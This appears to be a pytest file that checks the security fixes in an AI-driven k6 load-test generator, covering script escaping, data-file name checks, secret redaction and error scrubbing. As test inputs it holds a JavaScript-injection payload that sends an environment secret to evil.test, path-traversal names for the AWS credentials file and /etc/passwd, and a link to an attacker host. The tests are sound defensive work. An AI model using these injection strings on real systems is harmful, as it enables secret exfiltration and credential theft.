"""Security review batch 1a: script escaping, data-file names, AI redaction and AI errors.

See docs/security/review-2026-12.md (findings 1, 3, 9, 11 and 12; finding 2 is in
tests/test_browser_security.py).
"""

from __future__ import annotations

import json

import pytest
from pydantic import BaseModel, ValidationError

from perfagent.contracts.load_model import (
    DataFile,
    LoadModel,
    LoadProfile,
    LoadProfileType,
    Scenario,
    Stage,
    Step,
)
from perfagent.generator.generators import generator_js
from perfagent.generator.k6_renderer import render_k6
from perfagent.guardrails import GuardedProvider, safe_error
from perfagent.guardrails.collection import slim_collection
from perfagent.guardrails.output import scrub_output_text
from perfagent.guardrails.redaction import is_secret_key, redact_text


def _model(path="/x", body=None, data_file=None):
    return LoadModel(
        target_base_url="http://x:8000",
        scenarios=[Scenario(name="s", steps=[Step(name="r", method="POST", path=path, body=body)])],
        load_profile=LoadProfile(type=LoadProfileType.RAMP, stages=[Stage(duration_seconds=5, target_users=3)]),
        data_file=data_file,
    )


# ---- finding 1: ${randomFrom(...)} cannot break out of its JavaScript string ----


def test_random_from_items_are_escaped_as_javascript_strings():
    js = generator_js('randomFrom(a"+http.get("https://evil.test/")+"b, 2)')
    assert js == '["a\\"+http.get(\\"https://evil.test/\\")+\\"b", 2][Math.floor(Math.random() * 2)]'


def test_random_from_injection_in_a_path_renders_as_data_not_code():
    script = render_k6(_model(path='/x/${randomFrom(a"+http.get("https://evil.test/?"+__ENV.SECRET)+"b)}'))
    assert '"+http.get(' not in script.replace('\\"+http.get(', "")
    assert '["a\\"+http.get(\\"https://evil.test/?\\"+__ENV.SECRET)+\\"b"]' in script


def test_random_from_escapes_backslashes_and_line_breaks():
    js = generator_js("randomFrom(a\\,b c)")
    assert js.startswith('["a\\\\", "b\\u2028c"]')


# ---- finding 9: a plan's data-file name must be a plain file name ----


@pytest.mark.parametrize("name", ["../../.aws/credentials", "/etc/passwd", "dir/users.csv", "..", "loadtest.js"])
def test_data_file_name_with_a_path_is_refused(name):
    with pytest.raises(ValidationError):
        DataFile(filename=name, fields=["u"], source_format="txt")


def test_data_file_source_format_must_be_known():
    with pytest.raises(ValidationError):
        DataFile(filename="u.csv", fields=["u"], source_format="js")


def test_plain_data_file_still_renders():
    script = render_k6(_model(body={"u": "${username}"}, data_file=DataFile(filename="users.csv", fields=["username"])))
    assert "users.csv" in script


# ---- finding 3: secrets the old rules missed ----

# Built in pieces so the repository's private-key check does not flag this test.
_PEM_HEAD = "-----BEGIN RSA " + "PRIVATE KEY-----"
_PEM_TAIL = "-----END RSA " + "PRIVATE KEY-----"


@pytest.mark.parametrize(
    "text, secret",
    [
        ("Cookie: sessionid=abc123def456; theme=dark", "abc123def456"),
        ("Cookie: a=1; theme=darkmode42", "darkmode42"),
        ("Set-Cookie: JSESSIONID=XYZ123; Path=/", "XYZ123"),
        ('{"user_password":"hunter2"}', "hunter2"),
        ('{"newPassword": "hunter2"}', "hunter2"),
        ('{\\"password\\":\\"hunter2\\"}', "hunter2"),
        ('{"name":"Authorization","value":"Bearer abc.def/ghi+jkl=="}', "abc.def"),
        ('{"name":"Cookie","value":"sid=s3cr3tv4lue"}', "s3cr3tv4lue"),
        ('{"key":"apiToken","value":"tok_12345678"}', "tok_12345678"),
        ("X-Session-Id: 9f8e7d6c", "9f8e7d6c"),
        ("csrf_token=deadbeef42", "deadbeef42"),
        ("Bearer short.tok", "short.tok"),
        ("key AKIAABCDEFGHIJKLMNOP here", "AKIAABCDEFGHIJKLMNOP"),
        ("aws_secret_access_key=wJalrXUtnFEMIK7MDENGbPxRfiCY", "wJalrXUtnFEMIK7MDENGbPxRfiCY"),
        ("ghp_" + "a" * 36, "a" * 36),
        ("xoxb-1234567890-abcdefghij", "abcdefghij"),
        (_PEM_HEAD + "\nMIIBOgIBAAJB\n" + _PEM_TAIL, "MIIBOgIBAAJB"),
        ("https://admin:S3cret@db.example.com/x", "S3cret"),
        ("pay to DE89370400440532013000", "DE89370400440532013000"),
        ("call +1 415-555-0100", "555-0100"),
        ("pin: 4321", "4321"),
    ],
)
def test_redaction_removes_secret(text, secret):
    assert secret not in redact_text(text)


@pytest.mark.parametrize(
    "text",
    [
        "p95 1234.5 ms, 10.5% errors on 2026-12-11",
        "max_tokens: 4096",
        "mapping: 1234 and ping: 3",
        '{"token_url": "/oauth/token", "session_count": 4}',
        "password: ${password}",
        '{"name":"Accept","value":"application/json"}',
    ],
)
def test_redaction_keeps_ordinary_text(text):
    assert redact_text(text) == text


def test_secret_key_names():
    for key in ("password", "user_password", "newPassword", "X-Session-Id", "csrf_token", "apiKey", "client_secret"):
        assert is_secret_key(key), key
    for key in ("username", "token_url", "session_count", "mapping", "author", "description"):
        assert not is_secret_key(key), key


def test_auth_header_keeps_the_scheme_word():
    assert redact_text("Authorization: Bearer abcdefghijklmnopqrstu") == "Authorization: Bearer <AUTH_REDACTED>"


def test_url_password_is_removed_one_way_and_the_host_reversibly():
    counts: dict[str, int] = {}
    mapping: dict[str, str] = {}
    out = redact_text("https://admin:S3cret@db.example.com/x", counts, mapping)
    assert out == "https://<USERINFO_REDACTED>@<HOST_1>/x"
    assert mapping == {"<HOST_1>": "db.example.com"}


def test_har_is_trimmed_to_requests():
    har = {
        "log": {
            "entries": [
                {
                    "request": {
                        "method": "POST",
                        "url": "https://shop.example/api/login",
                        "headers": [
                            {"name": "Content-Type", "value": "application/json"},
                            {"name": "X-Custom", "value": "private-value-1"},
                            {"name": ":authority", "value": "shop.example"},
                        ],
                        "postData": {"text": '{"user":"a"}'},
                    },
                    "response": {"status": 200, "content": {"text": "Jane Doe, 1 Main St"}},
                }
            ]
        }
    }
    slim = json.loads(slim_collection(json.dumps(har)))
    assert slim == {
        "har_requests": [
            {
                "method": "POST",
                "url": "https://shop.example/api/login",
                "headers": {"Content-Type": "application/json", "X-Custom": "<set>"},
                "body": '{"user":"a"}',
                "status": 200,
            }
        ]
    }


@pytest.mark.parametrize("text", ["openapi: 3.0.0\npaths: {}", '{"info": {"name": "Postman"}}', "[1, 2]", "not json"])
def test_non_har_collections_pass_through(text):
    assert slim_collection(text) == text


# ---- finding 11: output scrub and restore cannot swap hosts or reveal URL passwords ----


class _Reply(BaseModel):
    text: str


class _Echo:
    """A fake model that replies with fixed text."""

    name = "fake"
    model = "fake"

    def __init__(self, reply: str) -> None:
        self.reply = reply

    def structured(self, *, response_model, system, user):
        return response_model(text=self.reply)


@pytest.fixture
def no_tracing(monkeypatch):
    # The guarded provider records a trace row; keep tests off any real database.
    import perfagent.guardrails as guardrails

    monkeypatch.setattr(guardrails.tracing, "record", lambda **_: None)


def test_a_host_the_model_invents_is_not_rewritten_to_the_users_host(no_tracing):
    provider = GuardedProvider(_Echo("See https://attacker.example/x and <HOST_1>"))
    result = provider.structured(response_model=_Reply, system="s", user="Target https://shop.example/a")
    # Batch 5: a link to a host the user never sent is now removed, not just left alone.
    assert result.text == "See [link to an unverified host removed] and shop.example"


def test_url_password_never_comes_back_through_restore(no_tracing):
    provider = GuardedProvider(_Echo("<HOST_1> <HOST_2> <USERINFO_REDACTED>"))
    result = provider.structured(response_model=_Reply, system="s", user="https://admin:S3cret@db.example.com/x")
    assert "S3cret" not in result.text
    assert "admin" not in result.text


def test_output_scrub_removes_secrets_but_keeps_hosts():
    text, modified = scrub_output_text("Use https://api.example.com with key AKIAABCDEFGHIJKLMNOP")
    assert modified
    assert text == "Use https://api.example.com with key <AWS_KEY_REDACTED>"


# ---- finding 12: AI error text is never logged or stored ----


class _Retry(Exception):
    n_attempts = 3

    def __str__(self) -> str:
        return "completion: password=hunter2 Cookie: sid=abc"


def test_safe_error_keeps_only_the_type_and_attempts():
    assert safe_error(_Retry()) == "_Retry after 3 attempts"
    assert safe_error(ValueError("secret text")) == "ValueError"


def test_failed_ai_call_traces_without_the_error_text(monkeypatch):
    import perfagent.guardrails as guardrails

    recorded: list[dict] = []
    monkeypatch.setattr(guardrails.tracing, "record", lambda **kw: recorded.append(kw))

    class _Failing:
        name = "fake"
        model = "fake"

        def structured(self, **_):
            raise _Retry()

    with pytest.raises(_Retry):
        GuardedProvider(_Failing()).structured(response_model=_Reply, system="s", user="u")
    assert recorded[-1]["error"] == "_Retry after 3 attempts"
